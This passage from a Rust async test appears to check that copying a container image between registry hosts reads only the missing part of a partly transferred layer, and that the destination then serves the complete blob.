        &format!("{}/lib/big:v1", host(&src)),
        &format!("{}/c/big:v1", host(&dst)),
        &o,
    )
    .await
    .unwrap();
    let served = src
        .hub
        .store
        .counters
        .bytes_served
        .load(std::sync::atomic::Ordering::Relaxed)
        - before;
    assert_eq!(
        served,
        (layer.bytes.len() - have + img.config.bytes.len()) as u64,
        "only the rest was read"
    );
    let (st, _, got) = dst
        .get_bytes(&format!("/v2/c/big/blobs/{}", layer.digest()))
        .await;
    assert_eq!((st, got), (200, layer.bytes.clone()));
}
